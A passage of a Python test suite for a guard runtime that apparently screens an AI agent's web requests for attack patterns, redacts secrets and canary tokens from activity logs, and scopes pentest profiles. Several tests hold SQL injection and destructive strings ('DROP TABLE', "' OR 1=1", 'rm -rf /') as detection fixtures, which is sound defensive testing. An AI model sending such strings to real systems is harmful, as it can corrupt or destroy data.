        assert rt.body_unpacked(b"x", [("Content-Encoding", "gzip, gzip, gzip, gzip, gzip")]) == b"x"


def test_body_is_text(scenario):
    if scenario == "happy":
        assert rt.body_is_text("application/json") and rt.body_is_text("") and rt.body_is_text("application/vnd.api+json")
        assert rt.body_is_text("application/octet-stream", b'{"a": 1}')
    elif scenario == "sad":
        assert not rt.body_is_text("image/png", b"\x89PNG\r\n\x1a\n\x00\x00") and not rt.body_is_text("application/foo", b"")
    else:  # a character cut at the end of what is looked at is no binary; a control byte is
        assert rt.body_is_text("application/foo", b"caf" + "é".encode()[:1]) and not rt.body_is_text("application/foo", b"a\x07b")


def test_body_head(scenario):
    parts = [(b"r1", b"aaaa"), (b"r2", b"bbbb"), (b"r3", b"cccc")]
    if scenario == "happy":  # a text body is read to the limit, and all of it goes on
        chained, data = rt.body_head(iter(parts), "application/json", [], 6)
        assert data == b"aaaabbbb" and list(chained) == parts
    elif scenario == "sad":  # a binary one of a type that says nothing: only what came to look at it is held, all goes on
        chained, data = rt.body_head(iter([(b"r1", b"\x00" * 3000), (b"r2", b"bbbb")]), "image/png", [], 10)
        assert data == b"\x00" * 3000 and list(chained) == [(b"r1", b"\x00" * 3000), (b"r2", b"bbbb")]
    else:  # none at all
        chained, data = rt.body_head(iter([]), "text/plain", [], 6)
        assert data == b"" and list(chained) == []


def test_embed_found_at(scenario):
    text = 'x {"redirect_uris": ["http://127.0.0.1:1/cb"]}'
    if scenario == "happy":  # the URL, where it begins in the text read, and that text
        url, start, read = next(rt.embed_found_at(text))
        assert url == "http://127.0.0.1:1/cb" and read[start:].startswith("http://") and read == text
    elif scenario == "sad":
        assert list(rt.embed_found_at("nothing")) == []
    else:  # the escapes are undone first: the position is in that text
        url, start, read = next(rt.embed_found_at("a\\/b http:\\/\\/a.example.org\\/x"))
        assert url.startswith("http://a.example.org") and read[start:].startswith("http")


def test_embed_found(scenario):
    if scenario == "happy":
        assert list(rt.embed_found("see http://a.example.org/x and //b.example.org/y")) == [
            "http://a.example.org/x", "https://b.example.org/y"]
    elif scenario == "sad":
        assert list(rt.embed_found("no url here, a//b")) == [] and list(rt.embed_found("")) == []
    else:  # a client's reading of a broken one; the escapes of HTML and JSON
        assert list(rt.embed_found("http:/a.example.org")) == ["http://a.example.org"]
        assert list(rt.embed_found("http&#58;//a.example.org")) == ["http://a.example.org"]


def test_attack_value(scenario):
    if scenario == "happy":
        assert rt.attack_value("sqli", "allow+except=destructive-sql") == ("allow", {"destructive-sql": "block"}, ())
    elif scenario == "sad":
        for bad in ("deny", "allow+except=nothing", "allow+bogus=1", "allow+allow=drop"):
            with pytest.raises(ValueError):
                rt.attack_value("sqli", bad)
    else:  # a sub-rule that asks, labels of the category itself
        assert rt.attack_value("sqli", "report+except=destructive-sql:ask")[1] == {"destructive-sql": "ask"}
        assert rt.attack_value("destructive-sql", "block+allow=insert") == ("block", {}, ("insert",))


def test_attack_plan(scenario):
    if scenario == "happy":
        plan = rt.attack_plan({"sqli@example.org": "allow+except=destructive-sql"}, "app.example.org")
        assert plan["sqli"]["base"] == "allow" and plan["sqli"]["except"] == {"destructive-sql": "block"}
        assert plan["sqli"]["explicit"] and not plan["destructive-sql"]["explicit"]
    elif scenario == "sad":
        assert {info["base"] for info in rt.attack_plan({}, "example.org").values()} == {"off"}
    else:  # another host: nothing; test-actions give the four their report
        assert rt.attack_plan({"sqli@example.org": "block"}, "example.net")["sqli"]["base"] == "off"
        both = rt.attack_plan({"test-actions": "all"}, "example.net")
        assert both["xss"]["base"] == "report" and both["destructive-sql"]["base"] == "off" and not both["xss"]["explicit"]


def test_attack_wanted(scenario):
    if scenario == "happy":
        assert rt.attack_wanted(rt.attack_plan({"sqli": "block"}, "x.example.org")) == {"sqli"}
        assert rt.attack_wanted(rt.attack_plan({"sqli": "allow+except=destructive-sql"}, "x.example.org")) == {
            "destructive-sql"}
    elif scenario == "sad":
        assert rt.attack_wanted(rt.attack_plan({}, "x.example.org")) == set()
        assert rt.attack_wanted(rt.attack_plan({"sqli": "allow"}, "x.example.org")) == set()
    else:
        assert rt.attack_wanted(rt.attack_plan({"command-injection": "allow+except=destructive-commands"}, "x.org")) == {
            "command-injection"}


def test_attack_judge(scenario):
    drop = {"category": "destructive-sql", "label": "drop", "where": "query", "param": "id", "encoding": "plain",
            "excerpt": "DROP TABLE"}
    if scenario == "happy":
        plan = rt.attack_plan({"sqli": "allow+except=destructive-sql"}, "x.example.org")
        judged = rt.attack_judge(plan, [dict(drop)])
        assert [(j["action"], j["decided"], j["lift"]) for j in judged] == [("block", "sqli", "sqli")]
    elif scenario == "sad":
        assert rt.attack_judge(rt.attack_plan({}, "x.example.org"), [dict(drop)]) == []
        assert rt.attack_judge(rt.attack_plan({"sqli": "allow"}, "x.example.org"), [dict(drop)]) == []
    else:  # the sub-rule's own decision replaces the exception; +allow= lets a label pass
        plan = rt.attack_plan({"sqli": "allow+except=destructive-sql", "destructive-sql": "allow"}, "x.example.org")
        assert rt.attack_judge(plan, [dict(drop)]) == []
        plan = rt.attack_plan({"destructive-sql": "block+allow=drop"}, "x.example.org")
        assert rt.attack_judge(plan, [dict(drop)]) == []


def test_attack_looks_only(scenario):
    if scenario == "happy":  # a last word that only looks, the segment after, a user interface's drop-down
        assert rt.attack_looks_only("delete-preview") and rt.attack_looks_only("purge-cache-status")
        assert rt.attack_looks_only("deleteUserPreview") and rt.attack_looks_only("delete", ["preview"])
        assert rt.attack_looks_only("delete-dry-run") and rt.attack_looks_only("drop-down-options")
    elif scenario == "sad":  # what deletes
        assert not rt.attack_looks_only("delete") and not rt.attack_looks_only("delete-all")
        assert not rt.attack_looks_only("delete-preview-and-run") and not rt.attack_looks_only("drop-table")
    else:  # one segment after only (delete/preview/now), nothing after, no words at all
        assert not rt.attack_looks_only("delete", ["preview", "now"]) and not rt.attack_looks_only("delete", [])
        assert not rt.attack_looks_only("")


def test_embed_loopback(scenario):
    if scenario == "happy":
        assert rt.embed_loopback("localhost") and rt.embed_loopback("127.0.0.1") and rt.embed_loopback("::1")
    elif scenario == "sad":
        assert not rt.embed_loopback("192.0.2.1") and not rt.embed_loopback("example.org")
    else:  # a name below localhost, the whole 127/8, a name that only ends like it
        assert rt.embed_loopback("app.localhost") and rt.embed_loopback("127.1.2.3") and not rt.embed_loopback("notlocalhost")


def test_attack_unblock(scenario):
    item = {"action": "block", "lift": "sqli"}
    if scenario == "happy":
        text = rt.attack_unblock([item], "app.example.org")
        assert "--decide sqli@app.example.org=allow" in text and "approvals kinds RUN" in text
    elif scenario == "sad":  # the policy forbids it: only the administrator can
        text = rt.attack_unblock([item], "app.example.org", forbid=["sqli"])
        assert "forbids loosening sqli" in text and "--decide" not in text
    else:  # a forbidden test-actions set holds back the set, never the kind's own lift (review 3: never a dead end)
        text = rt.attack_unblock([item], "app.example.org", forbid=["test-actions"])
        assert "--decide sqli@app.example.org=allow" in text and "forbids loosening" not in text


def test_secret_forms(scenario):
    if scenario == "happy":  # itself, URL-encoded, hex and base64
        forms = rt.secret_forms("s3cr3t/value")
        assert forms["s3cr3t/value"] == "plain" and forms["s3cr3t%2Fvalue"] == "url"
        assert any(encoding == "hex" for encoding in forms.values()) and "czNjcjN0L3ZhbHVl" in forms
    elif scenario == "sad":  # a short value: only itself (no form under 8 characters)
        assert rt.secret_forms("abc") == {"abc": "plain"}
    else:  # the lower-case URL form is kept too
        assert "s3cr3t%2fvalue" in rt.secret_forms("s3cr3t/value")


def test_redaction_values(scenario):
    if scenario == "happy":  # every form, longest first
        found = rt.redaction_values(["s3cr3tvalue1"])
        assert "s3cr3tvalue1" in found and [len(text) for text in found] == sorted(map(len, found), reverse=True)
    elif scenario == "sad":  # shorter than 6 characters or no text: nothing
        assert rt.redaction_values(["abc12", None, 123]) == []
    else:  # one value given twice is listed once
        assert rt.redaction_values(["s3cr3tvalue1", "s3cr3tvalue1"]) == rt.redaction_values(["s3cr3tvalue1"])


def test_masked_values(scenario):
    cfg = {"secret_names": ["TOKEN", "MISSING"], "masked_values": ["canary-tok-123"]}
    if scenario == "happy":  # the named secrets' values and the canaries, in every form
        found = rt.masked_values(cfg, {"TOKEN": "s3cr3tvalue1", "OTHER": "plainvalue99"})
        assert {"s3cr3tvalue1", "canary-tok-123"} <= set(found) and "plainvalue99" not in found
    elif scenario == "sad":  # nothing named, no canary: nothing masked
        assert rt.masked_values({}, {"TOKEN": "s3cr3tvalue1"}) == []
    else:  # a named variable the agent does not get is skipped; the canaries stay
        assert set(rt.masked_values(cfg, {})) >= {"canary-tok-123"} and "s3cr3tvalue1" not in rt.masked_values(cfg, {})


def test_masked_values_reads_the_run_folder(scenario, tmp_path):
    if scenario == "happy":  # the canary tokens of the run's folder, in every form
        (tmp_path / "masked-values.json").write_text(json.dumps({"values": ["canary-tok-123"]}))
        assert "canary-tok-123" in rt.masked_values({}, {}, directory=tmp_path)
    elif scenario == "sad":  # no file, or one that is none: nothing
        assert rt.masked_values({}, {}, directory=tmp_path) == []
        (tmp_path / "masked-values.json").write_text("{not json")
        assert rt.masked_values({}, {}, directory=tmp_path) == []
    else:  # values that are no list, or no text
        (tmp_path / "masked-values.json").write_text(json.dumps({"values": "canary-tok-123"}))
        assert rt.masked_values({}, {}, directory=tmp_path) == []
        (tmp_path / "masked-values.json").write_text(json.dumps({"values": [5, None, "short"]}))
        assert rt.masked_values({}, {}, directory=tmp_path) == []


def test_attack_why(scenario):
    item = {"category": "sqli", "label": "tautology", "where": "query", "param": "q", "encoding": "percent",
            "excerpt": "' OR 1=1", "action": "block", "decided": "sqli@example.org", "lift": "sqli"}
    if scenario == "happy":
        text = rt.attack_why([item], "example.org")
        assert text.startswith("security test pattern refused: this request to example.org carries sqli (tautology")
    elif scenario == "sad":
        assert rt.attack_why([{**item, "action": "ask"}], "example.org", ask=True).startswith("security test pattern asked")
    else:  # more findings are counted
        assert "(and 1 more)" in rt.attack_why([item, {**item, "label": "union-select"}], "example.org")


def test_attack_request(scenario):
    class Server:
        asker = None

        def __init__(self, decided):
            self.decided = decided

        def decisions(self):
            return self.decided

        def profile_for(self, host):
            return None

        def provider_request(self, *args):
            return False

        def guard_settings(self):
            return {}
    headers = [("Host", "example.org")]
    parts = [(b"", b"")]
    if scenario == "happy":
        entry = {}
        passed = rt.attack_request(Server({"destructive-sql": "report"}), {}, "/?q=1%3B%20DROP%20TABLE%20t", headers, parts,
                                   entry, {}, "example.org", "GET", "example.org", "/", None, "http", 80)
        assert list(passed) == parts  # (read, and passed on as it came)
        assert entry["attack_patterns"]["action"] == "report"
    elif scenario == "sad":
        with pytest.raises(rt.GuardRefused) as refused:
            rt.attack_request(Server({"destructive-http": "block"}), {}, "/x", headers, parts, {}, {}, "example.org",
                              "DELETE", "example.org", "/x", None, "http", 80)
        assert refused.value.rule == "test-action" and "destructive-http@example.org=allow" in refused.value.reason
    else:  # nothing decided: the parts are not even read
        assert rt.attack_request(Server({}), {}, "/?q=DROP%20TABLE%20t", headers, parts, {}, {}, "example.org", "GET",
                                 "example.org", "/", None, "http", 80) is parts


# -- the setting redact_activity (user 2026-12-10): the records keep what the agent sent unless it is on ------------

def test_set_activity_redaction(scenario, monkeypatch):
    monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", False)
    if scenario == "happy":
        rt.set_activity_redaction(True)
        assert rt.activity_redaction() is True
        rt.set_activity_redaction(False)
        assert rt.activity_redaction() is False
    elif scenario == "sad":  # anything but true is off (a damaged configuration never redacts by accident or hides it)
        for value in (None, "yes", 1, [], {}):
            rt.set_activity_redaction(True)
            rt.set_activity_redaction(value)
            assert rt.activity_redaction() is False
    else:
        rt.set_activity_redaction(True)
        rt.set_activity_redaction(True)
        assert rt.ACTIVITY_REDACTION == {"on": True}


def test_activity_redaction(scenario, monkeypatch):
    if scenario == "happy":
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", True)
        assert rt.activity_redaction() is True
    elif scenario == "sad":  # off is what a start without the setting has
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", False)
        assert rt.activity_redaction() is False
    else:  # (a fresh runtime: off)
        assert s.load_runtime().activity_redaction() is False


def test_record_text(scenario, monkeypatch):
    text = "password=hunter2 and Bearer abcdefghijkl"
    if scenario == "happy":
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", True)
        assert rt.record_text(text) == "password=[redacted] and Bearer [redacted]"
    elif scenario == "sad":
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", False)
        assert rt.record_text(text) == text
    else:
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", True)
        assert rt.record_text("") == "" and rt.record_text("plain words") == "plain words"
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", False)
        assert rt.record_text("") == ""


def test_record_headers(scenario, monkeypatch):
    headers = [["Authorization", "Bearer x"], ["Cookie", "a=b"], ["X-Session", "s-1"], ["Accept", "*/*"]]
    if scenario == "happy":  # off: exactly as sent or received, the logins too (the user, 2026-12-11)
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", False)
        assert rt.record_headers(headers) == headers
    elif scenario == "sad":  # on: as redact_headers
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", True)
        assert rt.record_headers(headers) == rt.redact_headers(headers)
    else:
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", False)
        assert rt.record_headers([]) == []
        assert rt.record_headers([["Set-Cookie", "a"], ["X-Api-Key", "c"]]) == [["Set-Cookie", "a"], ["X-Api-Key", "c"]]


def test_json_plain(scenario):
    if scenario == "happy":
        assert rt.json_plain({"a": [1, "b", None, True]}) == {"a": [1, "b", None, True]}
    elif scenario == "sad":  # what JSON has no type for is its repr(); a tuple is a list
        assert rt.json_plain({"a": object, 3: (1, 2)}) == {"a": "<class 'object'>", 3: [1, 2]}
    else:
        assert rt.json_plain(None) is None and rt.json_plain("") == "" and rt.json_plain({}) == {}


def test_record_json(scenario, monkeypatch):
    value = {"session_id": "s-1", "n": 1}
    if scenario == "happy":
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", False)
        assert json.loads(rt.record_json(value)) == value
    elif scenario == "sad":
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", True)
        assert json.loads(rt.record_json(value)) == {"session_id": "[redacted]", "n": 1}
    else:  # (a question's text is redacted whatever the setting says)
        monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", False)
        assert rt.record_json({"ä": "ö"}, ensure_ascii=False) == '{"ä": "ö"}'
        assert json.loads(rt.redacted_json(value)) == {"session_id": "[redacted]", "n": 1}


def test_change_value(scenario):
    if scenario == "happy":
        assert rt.change_value({"include_usage": True}) == {"include_usage": True}
    elif scenario == "sad":  # a value too long to keep is its size
        found = rt.change_value("x" * 5000)
        assert found["size"] > 5000 and "too long" in found["note"]
    else:
        assert rt.change_value(None) is None and rt.change_value("") == "" and rt.change_value([]) == []


def test_json_changes(scenario):
    found = []
    if scenario == "happy":
        rt.json_changes({"a": 1, "b": {"c": 2}}, {"a": 1, "b": {"c": 3}, "d": 4}, "", found)
        assert found == [{"field": "b.c", "from": 2, "to": 3}, {"field": "d", "to": 4}]
    elif scenario == "sad":  # something that is no dictionary is one change as a whole; a removed key has no "to"
        rt.json_changes([1], [2], "x", found)
        rt.json_changes({"k": 1}, {}, "y", found)
        assert found == [{"field": "x", "from": [1], "to": [2]}, {"field": "y.k", "from": 1}]
    else:
        rt.json_changes({}, {}, "", found)
        rt.json_changes(1, 2, "", found)
        assert found == [{"field": "(body)", "from": 1, "to": 2}]


def test_body_changes(scenario):
    if scenario == "happy":
        assert rt.body_changes(b'{"stream": true}', b'{"stream": true, "stream_options": {"include_usage": true}}') == [
            {"field": "stream_options", "to": {"include_usage": True}, "why": "proxy"}]
    elif scenario == "sad":  # a body that is no JSON object is one change that says so
        found = rt.body_changes(b"plain", b"other")
        assert found[0]["field"] == "(body)" and "not JSON" in found[0]["note"]
    else:  # equal bodies: no change; a reason function names the why; at most CHANGES_LIMIT
        assert rt.body_changes(b"{}", b"{}") == []
        assert rt.body_changes(b'{"a":1}', b'{"a":2}', lambda field: "the budget")[0]["why"] == "the budget"
        many = rt.body_changes(b"{}", json.dumps({str(n): n for n in range(100)}).encode())
        assert len(many) == rt.CHANGES_LIMIT


def test_change_reasons(scenario):
    if scenario == "happy":
        why = rt.change_reasons({"spend_include_usage": True})
        assert why("stream_options.include_usage") == "budget" and why("usage") == "budget"
    elif scenario == "sad":
        assert rt.change_reasons({"llm_loop": {"action": "note"}})("tool_choice") == "loop guard"
    else:  # nothing in the record: the --llm server's parameters when there is one, else the proxy
        assert rt.change_reasons({}, {"name": "gpu"})("temperature") == "llm server"
        assert rt.change_reasons({})("temperature") == "proxy"


def test_header_changes(scenario, monkeypatch):
    agent = [["Host", "x"], ["Authorization", "Bearer placeholder"]]
    monkeypatch.setitem(rt.ACTIVITY_REDACTION, "on", scenario != "edge")  # (edge: redaction off, values as they went)
    if scenario == "happy":  # a replaced key is named; with redaction on, never its value
        head = b"GET / HTTP/1.1\r\nHost: x\r\nAuthorization: Bearer the-real-key\r\n\r\n"
        assert rt.header_changes(agent, head) == [
            {"header": "Authorization", "change": "changed", "from": "[redacted]", "to": "[redacted]"}]
    elif scenario == "sad":  # a head that is not complete or not an HTTP head: nothing
        assert rt.header_changes(agent, b"GET / HTTP/1.1\r\nHost: x") == []
        assert rt.header_changes(agent, b"GET / HTTP/1.1\r\nbad header\r\n\r\n") == []
    else:  # the framing and the encoding are no change; an added header and a removed one are
        head = b"GET / HTTP/1.1\r\nHost: x\r\nAuthorization: Bearer placeholder\r\nContent-Length: 0\r\nX-New: 1\r\n\r\n"
        assert rt.header_changes(agent, head) == [{"header": "X-New", "change": "added", "to": "1"}]
        assert rt.header_changes(agent, b"GET / HTTP/1.1\r\nHost: x\r\n\r\n") == [
            {"header": "Authorization", "change": "removed", "from": "Bearer placeholder"}]


def test_redact_activity(scenario, monkeypatch):
    if scenario == "happy":
        assert s.redact_activity(s.parse_args(["claude", "--redact-activity"])) is True
    elif scenario == "sad":  # off without a word of it; --no-redact-activity wins over a default of true
        assert s.redact_activity(s.parse_args(["claude"])) is False
        a = s.parse_args(["claude", "--no-redact-activity"])
        a.redact_activity_default = True
        assert s.redact_activity(a) is False
    else:  # your default alone; a value that is not true is off
        a = s.parse_args(["claude"])
        a.redact_activity_default = True
        assert s.redact_activity(a) is True
        a.redact_activity_default = "yes"
        assert s.redact_activity(a) is False


def test_canary_token_values(scenario, monkeypatch, tmp_path):
    a = s.parse_args(["claude"])
    a.run_id = "run-redact-1"
    canary = s.load_canary_module()
    monkeypatch.setattr(s, "load_canary_module", lambda: canary)
    if scenario == "happy":  # the tokens of the run's canaries, from the record planting wrote
        monkeypatch.setattr(canary, "read_json",
                            lambda path: {"canaries": [{"tokens": {"a": "tok-one-0001", "b": "tok-two-0002"}}]})
        assert s.canary_token_values(a) == ["tok-one-0001", "tok-two-0002"]
    elif scenario == "sad":  # no record: none; never an error
        monkeypatch.setattr(canary, "read_json", lambda path: None)
        assert s.canary_token_values(a) == []
        monkeypatch.setattr(canary, "read_json", lambda path: (_ for _ in ()).throw(OSError("gone")))
        assert s.canary_token_values(a) == []
    else:  # entries without tokens, tokens that are no text
        monkeypatch.setattr(canary, "read_json",
                            lambda path: {"canaries": [{"tokens": None}, "x", {"tokens": {"a": 5}}]})
        assert s.canary_token_values(a) == []


def test_masked_values_for_config(scenario, monkeypatch, tmp_path):
    a = s.parse_args(["claude"])
    canary = s.load_canary_module()
    monkeypatch.setattr(s, "load_canary_module", lambda: canary)
    monkeypatch.setattr(s, "canary_token_values", lambda a: ["tok-one-0001", "tok-two-0002"])
    if scenario == "happy":  # in the run's folder (0600), none in the config the agent reads (report NV39)
        a.control_dir = tmp_path / "control"
        a.control_dir.mkdir()
        assert s.masked_values_for_config(a) == []
        written = a.control_dir / "masked-values.json"
        assert json.loads(written.read_text()) == {"values": ["tok-one-0001", "tok-two-0002"]}
        assert stat.S_IMODE(written.stat().st_mode) == 0o600
        assert {"tok-one-0001", "tok-two-0002"} <= set(rt.masked_values({}, {}, directory=a.control_dir))
    elif scenario == "sad":  # no folder (a probe, an MCP server's sandbox): they stay in the config, as before
        a.control_dir = None
        assert s.masked_values_for_config(a) == ["tok-one-0001", "tok-two-0002"]
        a.control_dir = tmp_path / "missing"  # (a folder that is not there: never an error)
        assert s.masked_values_for_config(a) == ["tok-one-0001", "tok-two-0002"]
    else:  # no tokens: nothing is written
        monkeypatch.setattr(s, "canary_token_values", lambda a: [])
        a.control_dir = tmp_path
        assert s.masked_values_for_config(a) == [] and not (tmp_path / "masked-values.json").exists()


# -- pentest profiles (runtime.py; docs/design/test-actions.md) --

def pentest_profile(**fields):
    return rt.profile_check({"format": rt.PROFILE_FORMAT, "version": 1, "name": "Contract profile", "decide": {}, **fields})


def test_profile_slug(scenario):
    if scenario == "happy":
        assert rt.profile_slug("Recon (passive)") == "recon-passive"
    elif scenario == "sad":
        for bad in ("", "...", None):
            with pytest.raises(ValueError):
                rt.profile_slug(bad)
    else:  # long names are cut, and no dash is left at the end
        assert rt.profile_slug("a" * 59 + " b") == "a" * 59 and rt.profile_slug("  X  ") == "x"


def test_scope_patterns(scenario):
    if scenario == "happy":
        assert rt.scope_patterns("Example.org, 192.0.2.0/24") == ["example.org", "192.0.2.0/24"]
    elif scenario == "sad":
        for bad in (["*"], ["192.0.2.5/24"], ["a b"], {"a": 1}, [5]):
            with pytest.raises(ValueError):
                rt.scope_patterns(bad)
    else:  # empty is every host; doubles go; an address is written in its short form
        assert rt.scope_patterns(None) == [] and rt.scope_patterns("") == []
        assert rt.scope_patterns(["2001:0db8::1", "2001:db8::1"]) == ["2001:db8::1"]


def test_scope_address(scenario):
    if scenario == "happy":
        assert rt.scope_address("192.0.2.1") and rt.scope_address("2001:db8::1")
    elif scenario == "sad":
        assert not rt.scope_address("example.org") and not rt.scope_address("")
    else:  # a network is no address; neither is a number with a mask
        assert not rt.scope_address("192.0.2.0/24") and not rt.scope_address("999.1.1.1")


def test_scope_covers(scenario):
    if scenario == "happy":
        scope = rt.scope_patterns(["example.org", "192.0.2.0/24", "*.lab.example.net"])
        assert rt.scope_covers(scope, "www.example.org") and rt.scope_covers(scope, "192.0.2.9")
        assert rt.scope_covers(scope, "a.lab.example.net")
    elif scenario == "sad":
        scope = rt.scope_patterns(["example.org", "192.0.2.0/24", "*.lab.example.net"])
        assert not rt.scope_covers(scope, "evilexample.org") and not rt.scope_covers(scope, "192.0.3.1")
        assert not rt.scope_covers(scope, "lab.example.net") and not rt.scope_covers(scope, "")
    else:  # no patterns: every host; an IPv4-mapped IPv6 address is the IPv4 one; a range's ends count
        assert rt.scope_covers([], "anything") and rt.scope_covers(["192.0.2.0/24"], "::ffff:192.0.2.9")
        assert rt.scope_covers(["192.0.2.5-192.0.2.9"], "192.0.2.9") and not rt.scope_covers(["192.0.2.5-192.0.2.9"], "192.0.2.10")


def test_profile_instant(scenario):
    if scenario == "happy":
        assert rt.profile_instant("1970-01-02T00:00:00Z") == 86400.0
        assert rt.profile_instant("1970-01-01 01:00 +01:00") == 0.0
    elif scenario == "sad":
        for bad in ("2026-12-12 09:00", "now", None, "2026-02-30T00:00Z"):
            with pytest.raises(ValueError):
                rt.profile_instant(bad)
    else:  # a zone with no colon, a zone below the date line
        assert rt.profile_instant("1970-01-01T00:00:00+0000") == 0.0
        assert rt.profile_instant("1969-12-31T19:00:00-05:00") == 0.0


def test_profile_window(scenario):
    if scenario == "happy":
        assert rt.profile_window({"from": "2026-12-12 09:00 +01:00", "until": "2026-12-12T18:00Z"}) == {
            "from": "2026-12-12T09:00:00+01:00", "until": "2026-12-12T18:00:00+00:00"}
    elif scenario == "sad":
        for bad in ({"from": "2026-12-12T09:00Z", "until": "2026-12-12T08:00Z"}, {"since": "x"}, "now"):
            with pytest.raises(ValueError):
                rt.profile_window(bad)
    else:  # none, empty, and one end only
        assert rt.profile_window(None) is None and rt.profile_window({}) is None
        assert rt.profile_window({"until": "2026-12-12T09:00Z"}) == {"until": "2026-12-12T09:00:00+00:00"}


def test_profile_window_state(scenario):
    window = {"from": "1970-01-01T00:01:00+00:00", "until": "1970-01-01T00:02:00+00:00"}
    if scenario == "happy":
        assert rt.profile_window_state(window, 90) == "active"
    elif scenario == "sad":
        assert rt.profile_window_state(window, 10) == "before" and rt.profile_window_state(window, 120) == "after"
    else:  # no window; the end is not inside it
        assert rt.profile_window_state(None, 10) == "active" and rt.profile_window_state(window, 119.9) == "active"


def test_profile_check(scenario):
    if scenario == "happy":
        made = pentest_profile(decide={"sqli": "allow+except=destructive-sql"}, scope=["Example.org"], rate=2)
        assert made["scope"] == ["example.org"] and rt.profile_check(made) == made
    elif scenario == "sad":
        for bad in (None, {}, {"format": rt.PROFILE_FORMAT, "version": 2, "name": "x", "decide": {}},
                    {"format": rt.PROFILE_FORMAT, "version": 1, "name": "x", "decide": {"pushes": "allow"}}):
            with pytest.raises(ValueError):
                rt.profile_check(bad)
    else:  # an unknown key is refused, a description is kept, a rate of null is none
        with pytest.raises(ValueError):
            rt.profile_check({**pentest_profile(), "run": "rm -rf /"})
        assert pentest_profile(description="d")["description"] == "d" and pentest_profile(rate=None)["rate"] is None


def test_profile_active(scenario):
    made = pentest_profile(scope=["example.org"])
    if scenario == "happy":
        assert rt.profile_active(made, "www.example.org") == (made, "")
    elif scenario == "sad":
        assert rt.profile_active(made, "other.example.net") == (None, "outside-scope")
    else:  # no profile; a window that has closed
        assert rt.profile_active(None, "x") == (None, "")
        closed = pentest_profile(window={"until": "1970-01-01T00:00:01Z"})
        assert rt.profile_active(closed, "x") == (None, "after")


def test_profile_view(scenario):
    made = pentest_profile(decide={"sqli": "allow"}, scope=["example.org"])
    if scenario == "happy":
        assert rt.profile_view({}, made) == {"sqli@example.org": "allow"}
    elif scenario == "sad":  # the run's own decision for the kind wins: nothing is added for it
        assert rt.profile_view({"sqli": "block"}, made) == {"sqli": "block"}
    else:  # no profile; a test-actions set that covers the kind; "none" ends the profile too
        assert rt.profile_view({"a": "b"}, None) == {"a": "b"}
        assert rt.profile_view({"test-actions": "sqli"}, made) == {"test-actions": "sqli"}
        assert rt.profile_view({"test-actions": "none"}, made) == {"test-actions": "none"}


def test_profile_plan(scenario):
    made = pentest_profile(decide={"sqli": "allow", "exfil": "allow"})
    if scenario == "happy":
        plan = rt.profile_plan({"sqli": "block"}, None, made)
        assert plan["decide"] == {} and plan["profile"] == made and plan["held"] == {}
        assert {"what": "sqli", "before": "block", "after": "allow"} in plan["diff"]
    elif scenario == "sad":  # what the policy forbids is held back
        plan = rt.profile_plan({}, None, made, forbid=["exfil"])
        assert plan["held"] == {"exfil": "exfil"} and plan["profile"]["decide"] == {"sqli": "allow"}
    else:  # take it off; an adjustment drops no decision; an approval scope below run holds the loosening
        assert rt.profile_plan({"pushes": "allow"}, made, None)["profile"] is None
        assert rt.profile_plan({"sqli": "block"}, made, made, adjust=True)["decide"] == {"sqli": "block"}
        assert set(rt.profile_plan({}, None, made, max_scope="once")["held"]) == {"sqli", "exfil"}


def test_read_profile(scenario, tmp_path):
    if scenario == "happy":
        rt.write_decisions(tmp_path, {}, pentest_profile(rate=4))
        assert rt.read_profile(tmp_path)["rate"] == 4
    elif scenario == "sad":
        assert rt.read_profile(tmp_path / "nowhere") is None
        (tmp_path / rt.DECIDE_FILE).write_text('{"decide": {}, "profile": {"name": 1}}')
        assert rt.read_profile(tmp_path) is None
    else:  # a state without a profile; a file that is no JSON
        rt.write_decisions(tmp_path, {"relays": "ask"})
        assert rt.read_profile(tmp_path) is None
        (tmp_path / rt.DECIDE_FILE).write_text("[")
        assert rt.read_profile(tmp_path) is None


def test_pentest_option(scenario):
    if scenario == "happy":
        assert s.pentest_option("scope")("Example.org, 192.0.2.0/24") == "example.org,192.0.2.0/24"
        assert s.pentest_option("rate")("2.50") == "2.5"
        assert s.pentest_option("window")("2026-12-12 09:00 +01:00,") == "2026-12-12T09:00:00+01:00,"
    elif scenario == "sad":
        for kind, bad in (("scope", "*"), ("rate", "0"), ("rate", "fast"), ("window", "tomorrow"), ("window", "2026-12-12T09:00Z")):
            with pytest.raises(argparse.ArgumentTypeError):
                s.pentest_option(kind)(bad)
    else:  # none is none; the end alone is a window
        assert s.pentest_option("scope")("none") == "none" and s.pentest_option("rate")(" NONE ") == "none"
        assert s.pentest_option("window")(",2026-12-12T09:00Z") == ",2026-12-12T09:00:00+00:00"


def test_load_pentest_profiles_module(scenario):
    module = s.load_pentest_profiles_module()
    if scenario == "happy":
        assert [item["id"] for item in module.builtins()][0] == "recon-passive"
    elif scenario == "sad":
        with pytest.raises(ValueError):
            module.find("no-such-profile")
    else:  # loaded once, with the launcher's own runtime
        assert s.load_pentest_profiles_module() is module and module.runtime() is s.RUNTIME


def test_pentest_profile_given(scenario):
    if scenario == "happy":
        a = s.parse_args(["claude", "--pentest-profile", "web-app-standard", "--pentest-rate", "3"])
        profile = s.pentest_profile_given(a)
        assert profile["name"] == "Web app standard" and profile["rate"] == 3
    elif scenario == "sad":
        with pytest.raises(ValueError):
            s.pentest_profile_given(s.parse_args(["claude", "--pentest-rate", "3"]))
        with pytest.raises(ValueError):
            s.pentest_profile_given(s.parse_args(["claude", "--pentest-profile", "nothing-known"]))
    else:  # none named: none; your default names one; the option wins over it
        assert s.pentest_profile_given(s.parse_args(["claude"])) is None
        assert s.pentest_profile_given(s.parse_args(["claude"]), {"pentest_profile": "recon-passive"})["name"] == "Recon (passive)"
        a = s.parse_args(["claude", "--pentest-profile", "lab-everything"])
        assert s.pentest_profile_given(a, {"pentest_profile": "recon-passive"})["name"] == "Lab: everything"


def test_pentest_effective(scenario):
